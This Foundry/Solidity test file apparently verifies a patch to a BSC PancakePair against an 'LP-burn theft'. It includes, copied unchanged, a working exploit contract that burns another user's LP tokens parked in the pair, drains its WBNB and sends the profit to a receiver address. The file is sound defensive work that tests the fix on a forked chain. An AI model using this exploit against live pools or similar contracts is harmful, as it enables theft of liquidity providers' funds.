// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the ATM LP-burn theft (BSC, June 2026).
//
// The fix (patch/fix.diff): every LP transfer into the PancakePair is credited to the account
// that moved it (liquidityCredit[msg.sender]), and burn() redeems only the caller's own credit
// instead of the pair's whole balanceOf[address(this)]. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/PancakePair.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-06-ATM_LP_Burn_exp --match-path test/ATM_LP_Burn_patch.sol -vv

interface IPairP {
    function burn(address to) external returns (uint256 amount0, uint256 amount1);
    function mint(address to) external returns (uint256 liquidity);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
    function transferFrom(address from, address to, uint256 value) external returns (bool);
    function approve(address spender, uint256 value) external returns (bool);
    function liquidityCredit(address) external view returns (uint256); // patched code only
}

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
}

interface IWBNBP {
    function withdraw(uint256 wad) external;
}

address constant P_ATTACKER = 0x0EB4075C87cCD23a7AE1E00D77B043e4e8cC5894;
address constant P_LP_OWNER = 0xBE8351C14e5108A57A545DFA8669Fa31aA6aDC68;
address constant P_PAIR = 0x9753A64fB7C233Fdc43f04daB9CcA88e1e229eBA;
address constant P_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant P_ATM = 0xFdC76B8b2F775656E8A867FcC3282c969D2d86b0;
address constant P_FINAL_PROFIT_RECEIVER = 0xfBa52f861E79C46333A308ba8f86bf136A44B2D3;
address constant P_BUILDER = 0x1266C6bE60392A8Ff346E8d5ECCd3E69dD9c5F20;
address constant P_DUST = 0xa44729b6039C1A9Aa3D8e6AD063d66e7ca18B06b;

/// The attack from test/ATM_LP_Burn_exp.sol (AtmLpBurnExploit), copied unchanged so it can run
/// against both versions of the pair.
contract AtmLpBurnAttack {
    address private immutable profitReceiver;

    constructor(address profitReceiver_) {
        profitReceiver = profitReceiver_;
    }

    receive() external payable {}

    function attack() external {
        require(msg.sender == P_ATTACKER, "only attacker");
        IPairP pair = IPairP(P_PAIR);

        (uint256 wbnbAmount, uint256 atmAmount) = pair.burn(address(this));
        require(wbnbAmount > 1600 ether, "WBNB not redeemed");
        require(atmAmount > 99_000_000 ether, "ATM not redeemed");

        IERC20P(P_ATM).transfer(P_PAIR, atmAmount);
        uint256 wbnbDustOut = IERC20P(P_WBNB).balanceOf(P_PAIR) - 1;
        pair.swap(wbnbDustOut, 0, P_DUST, "");

        uint256 wbnbBalance = IERC20P(P_WBNB).balanceOf(address(this));
        IERC20P(P_WBNB).transfer(address(this), wbnbBalance);

        uint256 builderPayment = 1_571_909_430_014_800_601_194;
        IWBNBP(P_WBNB).withdraw(builderPayment);
        (bool success,) = payable(P_BUILDER).call{value: builderPayment}("");
        require(success, "builder payment failed");

        IERC20P(P_WBNB).transfer(profitReceiver, IERC20P(P_WBNB).balanceOf(address(this)));
    }
}

/// Minimal stand-in for the PancakeRouter's removeLiquidity: pull the user's LP into the pair
/// with transferFrom, then burn it in the same call.
contract MiniRemoveLiquidity {
    function removeLiquidity(uint256 liquidity, address to) external returns (uint256, uint256) {
        IPairP(P_PAIR).transferFrom(msg.sender, P_PAIR, liquidity);
        return IPairP(P_PAIR).burn(to);
    }
}

contract ATMLpBurnPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x9753a64fb7c233fdc43f04dab9cca88e1e229eba.hex";
    IPairP constant PAIR = IPairP(P_PAIR);
    // The fork state already has code at this test contract's first CREATE address (the original
    // test hits CreateCollision there), so helper contracts are deployed with CREATE2.
    bytes32 constant SALT = keccak256("ATM_LP_Burn_patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 105_692_847);
        vm.label(P_PAIR, "ATM/WBNB Pancake pair");
        vm.label(P_WBNB, "WBNB");
        vm.label(P_ATM, "ATM");
    }

    function _applyPatch() internal {
        vm.etch(P_PAIR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _wbnb(address a) internal view returns (uint256) {
        return IERC20P(P_WBNB).balanceOf(a);
    }

    function _atm(address a) internal view returns (uint256) {
        return IERC20P(P_ATM).balanceOf(a);
    }

    /// Control: on the original code the parked LP is burned for the attacker.
    function test_vulnerable_parkedLpRedeemedByAnyone() public {
        uint256 pairWbnbBefore = _wbnb(P_PAIR);
        uint256 receiverBefore = _wbnb(P_FINAL_PROFIT_RECEIVER);
        AtmLpBurnAttack exploit = new AtmLpBurnAttack{salt: SALT}(P_FINAL_PROFIT_RECEIVER);

        vm.prank(P_ATTACKER);
        exploit.attack();

        uint256 profit = _wbnb(P_FINAL_PROFIT_RECEIVER) - receiverBefore;
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", _wbnb(P_PAIR), 18);
        emit log_named_decimal_uint("vulnerable: final receiver profit (WBNB)", profit, 18);
        assertEq(PAIR.balanceOf(P_PAIR), 0, "parked LP burned");
        assertEq(_wbnb(P_PAIR), 1, "pair WBNB drained to 1 wei");
        assertGt(profit, 32 ether, "attacker profit");
    }

    /// The patched pair: the same attack reverts and the pair keeps the LP and the reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 parkedLp = PAIR.balanceOf(P_PAIR);
        uint256 pairWbnbBefore = _wbnb(P_PAIR);
        uint256 pairAtmBefore = _atm(P_PAIR);
        uint256 receiverBefore = _wbnb(P_FINAL_PROFIT_RECEIVER);
        AtmLpBurnAttack exploit = new AtmLpBurnAttack{salt: SALT}(P_FINAL_PROFIT_RECEIVER);

        vm.prank(P_ATTACKER);
        vm.expectRevert(bytes("Pancake: INSUFFICIENT_LIQUIDITY_BURNED"));
        exploit.attack();

        emit log_named_decimal_uint("patched: parked LP still in the pair", PAIR.balanceOf(P_PAIR), 18);
        emit log_named_decimal_uint("patched: pair WBNB after", _wbnb(P_PAIR), 18);
        assertGt(parkedLp, 400_000 ether, "victim LP is parked in the pair");
        assertEq(PAIR.balanceOf(P_PAIR), parkedLp, "parked LP not burned");
        assertEq(_wbnb(P_PAIR), pairWbnbBefore, "pair WBNB untouched");
        assertEq(_atm(P_PAIR), pairAtmBefore, "pair ATM untouched");
        assertEq(_wbnb(P_FINAL_PROFIT_RECEIVER), receiverBefore, "no profit");
    }

    /// Gives `user` fresh LP: swap half of `wbnbIn` into ATM through the pair, then add liquidity.
    function _mintLp(address user, uint256 wbnbIn) internal returns (uint256 lp) {
        deal(P_WBNB, user, wbnbIn);
        (uint112 r0, uint112 r1,) = PAIR.getReserves(); // token0 = WBNB, token1 = ATM
        uint256 half = wbnbIn / 2;
        uint256 inWithFee = half * 9975;
        uint256 atmOut = (inWithFee * r1) / (uint256(r0) * 10_000 + inWithFee);
        vm.startPrank(user);
        IERC20P(P_WBNB).transfer(P_PAIR, half);
        PAIR.swap(0, atmOut, user, "");
        IERC20P(P_WBNB).transfer(P_PAIR, _wbnb(user));
        IERC20P(P_ATM).transfer(P_PAIR, _atm(user));
        lp = PAIR.mint(user);
        vm.stopPrank();
    }

    /// The router flow still works: transferFrom into the pair + burn in one call pays the user.
    function test_patched_removeLiquidityThroughRouterStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 lp = _mintLp(alice, 10 ether);
        assertGt(lp, 0, "alice minted LP");

        MiniRemoveLiquidity router = new MiniRemoveLiquidity{salt: SALT}();
        vm.prank(alice);
        PAIR.approve(address(router), lp);
        vm.prank(alice);
        (uint256 wbnbOut, uint256 atmOut) = router.removeLiquidity(lp, alice);

        emit log_named_decimal_uint("patched: alice LP minted", lp, 18);
        emit log_named_decimal_uint("patched: alice WBNB back", wbnbOut, 18);
        emit log_named_decimal_uint("patched: alice ATM back", atmOut, 18);
        assertEq(PAIR.balanceOf(alice), 0, "LP burned");
        assertEq(_wbnb(alice), wbnbOut, "WBNB paid to alice");
        assertGt(wbnbOut, 4.9 ether, "about half of the 10 WBNB back as WBNB");
        assertGt(atmOut, 0, "ATM paid");
        assertEq(PAIR.liquidityCredit(address(router)), 0, "credit consumed");
        assertGt(PAIR.balanceOf(P_PAIR), 400_000 ether, "the parked LP was not touched");
    }

    /// The victim's mistake on the patched pair: LP sent straight to the pair can no longer be
    /// burned by a third party, and its owner can still redeem it with burn(self).
    function test_patched_misplacedLpOnlyRedeemableBySender() public {
        _applyPatch();
        address bob = makeAddr("bob");
        address mallory = makeAddr("mallory");
        uint256 lp = _mintLp(bob, 10 ether);

        vm.prank(bob);
        PAIR.transfer(P_PAIR, lp); // the mistake
        assertEq(PAIR.liquidityCredit(bob), lp, "credited to bob");

        vm.prank(mallory);
        vm.expectRevert(bytes("Pancake: INSUFFICIENT_LIQUIDITY_BURNED"));
        PAIR.burn(mallory);

        vm.prank(bob);
        (uint256 wbnbOut, uint256 atmOut) = PAIR.burn(bob);
        emit log_named_decimal_uint("patched: bob recovered WBNB", wbnbOut, 18);
        emit log_named_decimal_uint("patched: bob recovered ATM", atmOut, 18);
        assertGt(wbnbOut, 4.9 ether, "bob gets his WBNB back");
        assertGt(atmOut, 0, "bob gets his ATM back");
        assertEq(_wbnb(mallory), 0, "mallory got nothing");
        assertEq(PAIR.liquidityCredit(bob), 0, "credit consumed");
    }
}
